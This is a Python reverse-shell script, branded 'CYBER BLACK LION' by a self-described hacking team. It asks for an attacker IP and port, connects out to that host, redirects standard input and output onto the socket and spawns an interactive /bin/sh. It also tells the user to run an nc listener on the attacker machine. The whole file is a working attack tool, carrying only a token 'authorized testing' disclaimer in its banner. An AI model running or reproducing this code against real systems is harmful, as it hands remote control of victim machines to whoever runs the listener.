#!/usr/bin/env python3
# -*- coding: utf-8 -*-

# ============================================================
#  CYBER BLACK LION - REVERSE SHELL v1.0
#  Developed by: CYBER BLACK LION
#  Team: LK-HACKERS SECURITY TEAM
#  Description: Advanced Reverse Shell with Dynamic Input
# ============================================================

import socket
import subprocess
import os
import sys
import time

# ==================== BANNER ====================
def display_banner():
    banner = """
\033[1;91m
  ██████╗██╗   ██╗██████╗ ███████╗██████╗ 
 ██╔════╝╚██╗ ██╔╝██╔══██╗██╔════╝██╔══██╗
 ██║      ╚████╔╝ ██████╔╝█████╗  ██████╔╝
 ██║       ╚██╔╝  ██╔══██╗██╔══╝  ██╔══██╗
 ╚██████╗   ██║   ██████╔╝███████╗██║  ██║
  ╚═════╝   ╚═╝   ╚═════╝ ╚══════╝╚═╝  ╚═╝
                                            
     ██████╗ ██╗      █████╗  ██████╗██╗  ██╗
    ██╔═══██╗██║     ██╔══██╗██╔════╝██║ ██╔╝
    ██║   ██║██║     ███████║██║     █████╔╝ 
    ██║   ██║██║     ██╔══██║██║     ██╔═██╗ 
    ╚██████╔╝███████╗██║  ██║╚██████╗██║  ██╗
     ╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝
\033[0m
\033[1;93m
  ╔════════════════════════════════════════════════════════╗
  ║     REVERSE SHELL v1.0 - CYBER BLACK LION             ║
  ║         LK-HACKERS SECURITY TEAM                      ║
  ║    "For Authorized Security Testing Only"              ║
  ╚════════════════════════════════════════════════════════╝
\033[0m
    """
    print(banner)

# ==================== GET TARGET INPUT ====================
def get_target():
    print("\033[1;36m[+] Enter Attacker IP Address: \033[0m", end="")
    ip = input().strip()
    if not ip:
        print("\033[1;31m[!] IP cannot be empty. Exiting.\033[0m")
        sys.exit(1)
    
    # Simple IP validation
    parts = ip.split('.')
    if len(parts) != 4:
        print("\033[1;31m[!] Invalid IP format. Exiting.\033[0m")
        sys.exit(1)
    for p in parts:
        if not p.isdigit() or not (0 <= int(p) <= 255):
            print("\033[1;31m[!] Invalid IP format. Exiting.\033[0m")
            sys.exit(1)
    
    print("\033[1;36m[+] Enter Attacker Port (e.g., 4444): \033[0m", end="")
    try:
        port = int(input().strip())
        if not (1 <= port <= 65535):
            raise ValueError
    except ValueError:
        print("\033[1;31m[!] Invalid port (must be 1-65535). Exiting.\033[0m")
        sys.exit(1)
    
    return ip, port

# ==================== CONNECT & SPAWN SHELL ====================
def connect(ip, port):
    try:
        print(f"\033[1;33m[+] Connecting to {ip}:{port} ...\033[0m")
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((ip, port))
        
        # Duplicate file descriptors for stdin, stdout, stderr
        os.dup2(s.fileno(), 0)  # stdin
        os.dup2(s.fileno(), 1)  # stdout
        os.dup2(s.fileno(), 2)  # stderr
        
        print("\033[1;32m[+] Connection established! Spawning shell...\033[0m")
        subprocess.call(["/bin/sh", "-i"])
    except socket.timeout:
        print("\033[1;31m[!] Connection timed out. Check IP and port.\033[0m")
        sys.exit(1)
    except ConnectionRefusedError:
        print("\033[1;31m[!] Connection refused. Ensure listener is running.\033[0m")
        sys.exit(1)
    except Exception as e:
        print(f"\033[1;31m[!] Connection failed: {e}\033[0m")
        sys.exit(1)

# ==================== MAIN ====================
if __name__ == "__main__":
    # Clear screen
    os.system('clear' if os.name == 'posix' else 'cls')
    
    display_banner()
    print("\033[1;31m[!] Ensure you have a listener on your attacker machine (e.g., nc -lvnp <port>)\033[0m")
    time.sleep(1)
    
    ip, port = get_target()
    connect(ip, port)
